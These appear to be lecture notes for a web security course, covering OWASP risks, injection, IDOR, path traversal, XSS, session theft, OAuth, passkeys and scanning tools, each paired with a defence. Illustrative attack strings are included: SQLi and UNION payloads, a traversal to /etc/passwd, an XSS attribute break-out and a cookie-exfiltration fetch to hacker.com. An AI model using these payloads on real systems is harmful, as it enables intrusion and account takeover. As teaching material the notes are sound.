# Web Security (Part 1)

## 1. Attack Surface

### The Golden Rule: "Never Trust the Client"

- The browser is entirely under the user's control
- Users can modify HTML, bypass JS validation, change HTTP headers and edit cookies
- Client-side validation is for user experience, not security
- **All security validation must happen on the server**

### Where Can We Be Attacked?

- **The server** (what the application reads and runs): forms, uploads, URL parameters, headers, cookies, unlinked API endpoints, objects nobody checks (BOLA), fields nobody meant you to set (mass assignment), the supply chain
- **The client** (what runs in the browser): `innerHTML = location.hash` is DOM XSS in one line; tokens in `localStorage`; a hacked chat widget reading the payment form (Magecart); a key in the JavaScript is a key everybody has
- **The person** (who is asked to decide): phishing and social engineering, the help desk and reset flow, consent screens

---

## 2. OWASP

**Open Web Application Security Project:** a non-profit foundation that works to improve software security.

- **OWASP Top 10:** a standard awareness document of the most critical web application security risks
- **2025 vs. 2021:** the main problems stay largely the same (Broken Access Control, Security Misconfiguration, Software Supply Chain Failures, ...)
- [Community content on attacks and defences](https://owasp.org/www-community/)

---

## 3. Key Vulnerabilities

### Injection (SQL Injection / SQLi)

Untrusted data arrives as part of a command.

```js
query = "SELECT * FROM users WHERE name = '" + userIn + "'";
```

**Potential Attacks:** the input `' OR '1'='1` closes the string and adds an always-true condition, returning every record:

```sql
SELECT * FROM users WHERE name = '' OR '1'='1'
```

`UNION` can read another table:

```sql
SELECT name, grade FROM grades WHERE student = 10050
UNION SELECT username, password FROM users
```

**Fix:** parameterised queries

- Never concatenate input into the SQL string
- Let the driver bind it: placeholders, not quotes
- The value arrives as data, never as code

### Insecure Direct Object References (IDOR)

Direct access to an object by user-supplied input, with no authorization check.

**Potential Attacks:** `GET /student/grades?id=10050` is yours; `?id=10051` returns another student's grades

**Fix:** check ownership on the server, every time

```js
if (current_user.id != grade.student_id) return 403;
```

UUIDs make enumeration harder, but do not replace that check.

### Filenames From the User

The client picks a name; the server resolves it.

- **Path traversal** (the name climbs out of the directory): `GET /files?file=../../../../etc/passwd`
- **Local file inclusion** (the name picks the code): `include($_GET['page']);` with `?page=../uploads/shell.php`

**Fix:** never take a path from the request. Resolve it and check it is still inside the root, or use a fixed map of names to files.

### Cross-Site Scripting (XSS)

The attacker attacks other users, not the database.

1. The attacker posts a comment: `<script>sendCookiesToAttacker()</script>`
2. The server saves the comment
3. When you view the page, your browser executes the script

**Variants**

- **Reflected XSS:** input is immediately returned in an error message or search result, e.g. `site.com/search?q=<script>...` sent by email
- **Attribute injection:** breaking out of an HTML attribute to add event handlers

```html
<img src="user.jpg" alt="USER_INPUT">
<!-- input: " onload="alert(1)  -->
<img src="user.jpg" alt="" onload="alert(1)">
```

### The Kill Chain: Stealing Sessions

**Goal:** steal the session ID (cookie) or the JWT and be the user.

A JWT is `header.payload.signature`: base64url, not encryption. Anyone can read it, and a guessable secret can forge it.

1. **Access:** the script reads the sensitive data
2. **Exfiltration:** the script sends it to the attacker
3. **Result:** the attacker copies the session ID from their logs and logs in as the victim

```js
var secret = document.cookie; // or localStorage
fetch('http://hacker.com/collect?cookie=' + secret);
```

### XSS Defences

- **Context-aware encoding (primary):** `<` becomes `&lt;`, so it is text and not code. Most modern frameworks do this automatically. Encoding, not filtering
- **HttpOnly cookies (defence in depth):** JavaScript cannot read the session cookie. The attacker does not get the session ID, but may still act as the user
- **Content Security Policy (CSP):** an HTTP header naming which scripts may run, e.g. `Content-Security-Policy: default-src 'self'`

### Broken Authentication

Usually a logic or configuration error, not a code bug.

**Common mistakes**

- Weak password policies (allowing "123456")
- No lockout mechanism (allowing brute force)
- Session IDs in the URL (visible in history and logs)

**Fix**

- Multi-factor authentication (MFA)
- Standard libraries for session management and authentication
- Don't roll your own crypto

---

## 4. Authentication Beyond Passwords

### Delegated Identity: OAuth 2.0 and OIDC

**Problem:** every site with its own password store is another place to lose one, and users reuse passwords.

**Solution:** the application never sees the password. An identity provider authenticates the user and the application receives a token.

- **OAuth 2.0** delegates authorisation: an access token, limited by scopes, lets a client call an API on your behalf
- **OIDC** adds identity: a signed ID token says who authenticated
- **SSO (Single Sign-On):** one identity provider, many applications that trust it

### The Authorisation Code Flow

1. The application sends an auth request: `GET /authorize?client_id=1a2b&redirect_uri=https://app/cb&scope=sheets&state=8f3c`
2. The OAuth service shows a login page; the user enters credentials
3. The OAuth service shows a consent page; the user consents
4. A code goes back to the application via the browser
5. The application sends a token request and gets an access token
6. The application calls the API: `GET /v4/sheets/1AbC...` with `Authorization: Bearer <token>`
7. The resource server checks the token and returns the data

### Federated Identity: Pros and Cons

- **Buys:** fewer passwords, one place to revoke access, and passkeys
- **Costs:** the application trusts a third party and must check the redirect URI. A forged callback stealing the code is the classic OAuth bug
- **Costs:** consent phishing (a real login page, granting a real scope to the wrong application)
- **For a person:** a password manager beats memory; a passkey beats both

### OAuth: The Principles It Skipped

| Principle | Problem | Fix |
|---|---|---|
| Least privilege | A bearer token is authority | Sender-constrained tokens |
| Complete mediation | `redirect_uri` is believed as sent | Exact match, `state`, PKCE |
| Fail-safe defaults | PKCE was optional; secrets went to clients that cannot keep them | Make both mandatory |
| Economy of mechanism | Four grants, and each pair of flows brought an attack | Remove the extras |

To look up: §7.9 consent phishing, §7.13 redirection, §7.15 mix-up.

### Passkeys (WebAuthn): No Shared Secret

- **A key pair per account:** the private key is stored safely (enclave, TPM or password manager); the server keeps only the public key
- **Enrol and sign in are one ceremony:** the site sends a challenge and its origin; the device makes a key, or signs the challenge with it
- **Nothing is shared:** a stolen user table holds public keys, and the key signs for the real origin only
- **Pros:** nothing to reuse, guess or phish
- **Problems:** stolen device, account recovery
- **With OAuth:** OAuth delegates access, a passkey proves identity

---

## 5. Defensive Architecture

- **Defence in depth:** if the firewall fails, authentication holds; if authentication fails, input validation holds
- **Least privilege:** the web server should not run as root; the DB user should not have `DROP TABLE` rights
- **Reduce the attack surface:** fewer dependencies, less user input
- **No security by obscurity:** a hidden URL is not a control (`robots.txt`, `/.git`, `/backup` are found by anyone who looks)
- **Logging and alerting**
- **Testing**
- **Take guidance from the OWASP Top 10**

---

## 6. The Security Toolbox

> **Warning:** using these tools without ownership or explicit written permission can be illegal. Use them only on your own projects or practice environments (OWASP Juice Shop, HackTheBox).

### Browser Developer Tools (F12)

- **Network tab:** API requests, headers and parameters hidden from the UI
- **Storage tab:** check for sensitive data in LocalStorage or cookies

### Crafting a Request by Hand

Take the browser's own request and change what it asks for or who it claims to be: F12 → Network → right-click → **Copy as cURL**.

```bash
curl -i 'http://127.0.0.1:8080/grades?id=10051' \
  -H 'Cookie: session=eyJhbGciOi...'
```

- `-i` prints status and headers: a 200 with somebody else's data is the whole flag
- A session cookie is a bearer credential, which is why HttpOnly matters: stealing one needs no password

### Automated Scanners

| Tool | What it does |
|---|---|
| `nmap --script vuln` | Known services, known CVEs |
| Gobuster / Dirb | Guess paths from a wordlist (`/admin`, `/backup`, `/.git`) |
| Nikto | Server versions, default files, header trivia |
| SQLMap | Automates injection once somebody has found it |

They find what is known and reachable. They do **not** find a missing ownership check or a guessable signing secret. `robots.txt` is also worth fetching: it lists paths the owner did not want crawled.

### Interception Proxies

- **Burp Suite (Community Edition):** a man-in-the-middle between browser and server. **Repeater** lets you change one parameter, resend and read the reply
- **OWASP ZAP:** the open-source alternative, with automated scanning

---

## Further Studies (Q&A)

**Q: What is CSRF? How does it differ from XSS, how is it mitigated, and where does it appear in the OWASP Top 10?**

A: CSRF tricks a logged-in user's browser into sending an unwanted authenticated request to a site, riding on cookies sent automatically. Unlike XSS, no attacker code runs in the victim's browser, it just forges a request using the victim's existing session. Mitigated with CSRF tokens, checking Origin/Referer, and SameSite cookies. It's no longer its own OWASP category, folded into A01 Broken Access Control since 2021.

**Q: What is SSRF? Risks, mitigations, and OWASP Top 10 location?**

A: SSRF tricks the server itself into making a request to a location the attacker chooses, often an internal-only system the server can reach but the attacker can't. Risk: reading internal services, cloud metadata endpoints (stealing instance credentials), bypassing firewalls. Mitigated with an allowlist of destinations, blocking private IP ranges, disabling unused URL schemes. It's its own category: A10:2021 Server-Side Request Forgery.

**Q: Insecure Deserialization (A08) — how can a modified serialized object (e.g. in a cookie) lead to RCE?**

A: Deserializing rebuilds an object from bytes the attacker fully controls. If the app deserializes untrusted data, a crafted payload can trigger special methods (constructors, __wakeup in PHP, readObject in Java) during rebuild, or chain existing code in the app's dependencies ("gadgets") into executing a system command, so controlling the serialized bytes becomes close to controlling code execution.
